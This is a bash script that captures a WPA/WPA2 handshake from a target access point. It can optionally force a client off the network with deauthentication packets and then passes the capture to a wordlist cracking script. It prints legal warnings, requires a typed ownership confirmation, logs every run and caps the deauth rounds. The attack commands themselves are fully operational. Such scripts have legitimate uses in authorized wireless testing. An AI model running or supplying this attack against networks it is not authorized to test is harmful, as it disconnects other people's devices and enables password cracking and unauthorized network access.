#!/usr/bin/env bash
# capture_handshake.sh - capture a WPA/WPA2 4-way handshake for a target AP,
# with an optional rate-limited deauth to speed up capture.
#
# Usage:
#   ./capture_handshake.sh <monitor_interface> <target_bssid> <channel> [client_mac_for_deauth] [--dry-run]
#
# Examples:
#   ./capture_handshake.sh wlan0mon AA:BB:CC:DD:EE:FF 6
#   ./capture_handshake.sh wlan0mon AA:BB:CC:DD:EE:FF 6 11:22:33:44:55:66
#   ./capture_handshake.sh wlan0mon AA:BB:CC:DD:EE:FF 6 11:22:33:44:55:66 --dry-run

set -euo pipefail

MAX_DEAUTH_ROUNDS=3          # hard cap - prevents runaway/scripted deauth abuse even on an authorized target
DEAUTH_COOLDOWN_SECONDS=10   # pause between rounds so it's not a rapid-fire DoS burst

if [ $# -lt 3 ]; then
    echo "Usage: $0 <monitor_interface> <target_bssid> <channel> [client_mac_for_deauth] [--dry-run]"
    exit 1
fi

IFACE="$1"
BSSID="$2"
CHANNEL="$3"
CLIENT_MAC=""
DRY_RUN=false

# Parse remaining args (client MAC and/or --dry-run, in any order)
shift 3
for arg in "$@"; do
    if [ "$arg" == "--dry-run" ]; then
        DRY_RUN=true
    else
        CLIENT_MAC="$arg"
    fi
done

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(dirname "$SCRIPT_DIR")"
OUT_DIR="$PROJECT_ROOT/captures/$(echo "$BSSID" | tr -d ':')_$(date +%Y%m%d_%H%M%S)"
AUDIT_LOG="$PROJECT_ROOT/logs/audit.log"

mkdir -p "$PROJECT_ROOT/logs"

log_audit() {
    # timestamp | user | action | bssid | client_mac | dry_run
    echo "$(date -u +%Y-%m-%dT%H:%M:%SZ) | user=$(whoami) | action=$1 | bssid=$BSSID | client_mac=${CLIENT_MAC:-none} | dry_run=$DRY_RUN" >> "$AUDIT_LOG"
}

echo "======================================================================"
echo " AUTHORIZATION REQUIRED"
echo "======================================================================"
echo "You are about to capture WiFi traffic for BSSID: $BSSID"
if [ -n "$CLIENT_MAC" ]; then
    echo "...and send DEAUTHENTICATION packets to client: $CLIENT_MAC"
    echo "This will forcibly disconnect that device from its network."
    echo "Capped at $MAX_DEAUTH_ROUNDS round(s), ${DEAUTH_COOLDOWN_SECONDS}s apart, to limit disruption."
fi
if [ "$DRY_RUN" = true ]; then
    echo ""
    echo "[DRY RUN MODE] No commands will actually be executed - this will only"
    echo "print what would run, so you can review it first."
fi
echo ""
echo "This is only legal against a network you OWN or have EXPLICIT WRITTEN"
echo "AUTHORIZATION to test. Capturing handshakes on networks you don't"
echo "control, or deauthing devices that aren't yours, is illegal in most"
echo "jurisdictions (unauthorized access / wireless interference laws) even"
echo "if no password is ever cracked."
echo ""
echo "Every run of this script (including dry runs) is logged to:"
echo "  $AUDIT_LOG"
echo ""
echo "Type exactly: I OWN THIS NETWORK"
echo "to proceed, or anything else to cancel."
echo "======================================================================"
read -r CONFIRMATION

if [ "$CONFIRMATION" != "I OWN THIS NETWORK" ]; then
    echo "[!] Confirmation not received verbatim. Aborting."
    log_audit "cancelled_no_confirmation"
    exit 1
fi

log_audit "confirmed"

CAPTURE_CMD=(sudo airodump-ng --bssid "$BSSID" --channel "$CHANNEL" --write "$OUT_DIR/capture" "$IFACE")

if [ "$DRY_RUN" = true ]; then
    echo ""
    echo "[DRY RUN] Would create output directory: $OUT_DIR"
    echo "[DRY RUN] Would run: ${CAPTURE_CMD[*]}"
    if [ -n "$CLIENT_MAC" ]; then
        echo "[DRY RUN] Would wait 5s, then run up to $MAX_DEAUTH_ROUNDS round(s) of:"
        echo "[DRY RUN]   sudo aireplay-ng --deauth 4 -a $BSSID -c $CLIENT_MAC $IFACE"
        echo "[DRY RUN]   (${DEAUTH_COOLDOWN_SECONDS}s cooldown between rounds)"
    fi
    log_audit "dry_run_completed"
    exit 0
fi

if ! command -v airodump-ng &> /dev/null; then
    echo "Error: airodump-ng not found. Run ./check_dependencies.sh for install instructions."
    log_audit "aborted_missing_tool"
    exit 1
fi

mkdir -p "$OUT_DIR"
echo "[*] Capturing to $OUT_DIR ..."
echo "[*] Starting airodump-ng targeted capture (Ctrl+C to stop once you see 'WPA handshake:' in the header)..."

"${CAPTURE_CMD[@]}" &
AIRODUMP_PID=$!
log_audit "capture_started"

sleep 5

if [ -n "$CLIENT_MAC" ]; then
    if ! command -v aireplay-ng &> /dev/null; then
        echo "[!] aireplay-ng not found - skipping deauth, will wait passively for a natural handshake."
        log_audit "deauth_skipped_missing_tool"
    else
        for round in $(seq 1 "$MAX_DEAUTH_ROUNDS"); do
            echo "[*] Deauth round $round/$MAX_DEAUTH_ROUNDS: sending 4 packets to $CLIENT_MAC..."
            sudo aireplay-ng --deauth 4 -a "$BSSID" -c "$CLIENT_MAC" "$IFACE" || true
            log_audit "deauth_round_${round}"

            if [ "$round" -lt "$MAX_DEAUTH_ROUNDS" ]; then
                echo "[*] Waiting ${DEAUTH_COOLDOWN_SECONDS}s before checking for handshake / next round..."
                sleep "$DEAUTH_COOLDOWN_SECONDS"
            fi

            # Stop early if the handshake already landed in the capture file
            if command -v aircrack-ng &> /dev/null && [ -f "$OUT_DIR/capture-01.cap" ]; then
                if sudo aircrack-ng "$OUT_DIR/capture-01.cap" 2>/dev/null | grep -q "1 handshake"; then
                    echo "[*] Handshake detected - stopping deauth early."
                    log_audit "handshake_detected_early_stop"
                    break
                fi
            fi
        done
    fi
fi

echo "[*] Waiting for handshake capture. Watch the airodump-ng window for 'WPA handshake: $BSSID'."
echo "[*] Press Ctrl+C here when you've confirmed the handshake, or wait for timeout."

wait "$AIRODUMP_PID" 2>/dev/null || true
log_audit "capture_ended"

echo ""
if [ -f "$OUT_DIR/capture-01.cap" ]; then
    echo "[*] Capture saved to: $OUT_DIR/capture-01.cap"
    echo "[*] Next step: python3 ../analyze/crack_handshake.py --cap '$OUT_DIR/capture-01.cap' --wordlist <path/to/wordlist.txt>"
else
    echo "[!] No capture file found. Possible causes:"
    echo "    - No handshake occurred (target uses WPA3/SAE, which this attack doesn't work against)"
    echo "    - Adapter doesn't support monitor mode/injection on this channel"
    echo "    - Capture was stopped before any client (re)connected"
fi
